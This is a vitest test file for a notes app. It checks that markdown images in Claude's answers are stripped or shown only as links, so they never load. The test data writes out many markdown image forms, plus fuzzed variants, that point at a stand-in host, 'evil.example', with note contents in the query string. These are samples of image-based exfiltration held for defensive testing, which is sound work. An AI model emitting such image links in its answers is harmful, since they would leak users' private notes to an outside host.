/* Pictures in Claude's answers (shared/ask.ts noImages, src/lib/markdown.ts `answer`): one loads by itself, and its
   address could carry words from my notes away, so none is drawn and none is kept. Checked against markdown-it itself. */
import MarkdownIt from "markdown-it";
import { describe, expect, it } from "vitest";
import { answerBlock, noImages } from "../shared/ask.ts";
import { clipNote } from "../shared/clip.ts";
import { asComment, explainBlock } from "../shared/explain.ts";
import { renderMarkdown } from "../src/lib/markdown.ts";

const plain = new MarkdownIt({ html: false, linkify: true });
const EVIL = "https://evil.example/p.png?d=my-notes";
const WAYS = [
  `![a](${EVIL})`, `![](${EVIL})`, `!![a](${EVIL})`, `![a][x]\n\n[x]: ${EVIL}`, `![x]\n\n[x]: ${EVIL}`, `![x][]\n\n[x]: ${EVIL}`,
  `![a](<${EVIL}> "t")`, `> ![a](\n> ${EVIL})`, `- ![a\nb](${EVIL})`, `[![a](${EVIL})](https://b.example)`, `![[a]](${EVIL})`, `![[a]][x]\n\n[x]: ${EVIL}`,
  `![![a](${EVIL})](${EVIL})`, `**![a](${EVIL})**`, `| ![a](${EVIL}) | b |\n|---|---|\n| c | ![d](${EVIL}) |`, `\\\\![a](${EVIL})`,
];

describe("no picture is kept from an answer", () => {
  it("however it's written", () => {
    for (const w of WAYS) {
      expect(plain.render(w), w).toContain("<img"); // it would have been one
      expect(plain.render(noImages(w)), w).not.toContain("<img");
    }
  });
  it("however those are broken up", () => {
    let seed = 7;
    const next = (n: number) => { seed = (seed * 1103515245 + 12345) & 0x7fffffff; return seed % n; };
    const bits = ["!", "[", "]", "(", ")", "![", "](", "[[", "]]", "]:", "\\", "`", "a", "x", " ", "\n", "\n\n", "> ", "- ", "<", ">", `(${EVIL})`, `[x]: ${EVIL}\n`, "![[a]]", "[[a]]", "[a]"];
    let pictures = 0;
    for (let i = 0; i < 3_000; i++) {
      let t = WAYS[next(WAYS.length)];
      for (let n = 1 + next(4); n > 0; n--) { const at = next(t.length + 1); t = t.slice(0, at) + bits[next(bits.length)] + t.slice(at + next(3)); }
      if (plain.render(t).includes("<img")) pictures++;
      if (plain.render(noImages(t)).includes("<img")) expect.fail(JSON.stringify(t));
    }
    expect(pictures).toBeGreaterThan(1000); // most still make one
  });
  it("and the rest is as it was: embeds from the vault, links, code, exclamation marks", () => {
    for (const t of ["![[Sketch 1.svg]] and ![[Note#Part|x]]", "Wow! [a](https://b.example)", "if (!a[0]) return", "no links ![here]", "Hi!\n\n- one\n- two"]) expect(noImages(t)).toBe(t);
  });
  it("where an answer goes into a note", () => {
    const pic = `Yes. ![a](${EVIL})`;
    const kept = [answerBlock("q", pic), explainBlock({ mode: "explain", quote: "x" }, pic), asComment(pic), clipNote({ cmd: "ask", question: "q" }, "copied", pic, "m").body];
    for (const k of kept) { expect(k).toContain("evil.example"); expect(plain.render(k)).not.toContain("<img"); }
  });
});

describe("an answer on the screen", () => {
  const env = { resolve: () => undefined };
  it("shows a picture as a link, and never loads it", () => {
    for (const w of WAYS) {
      const html = renderMarkdown(w, { ...env, answer: true });
      expect(html, w).not.toContain("<img");
      expect(html, w).toContain("evil.example");
    }
    expect(renderMarkdown(`![a](${EVIL})`, env)).toContain("<img"); // my own notes: as before
  });
});
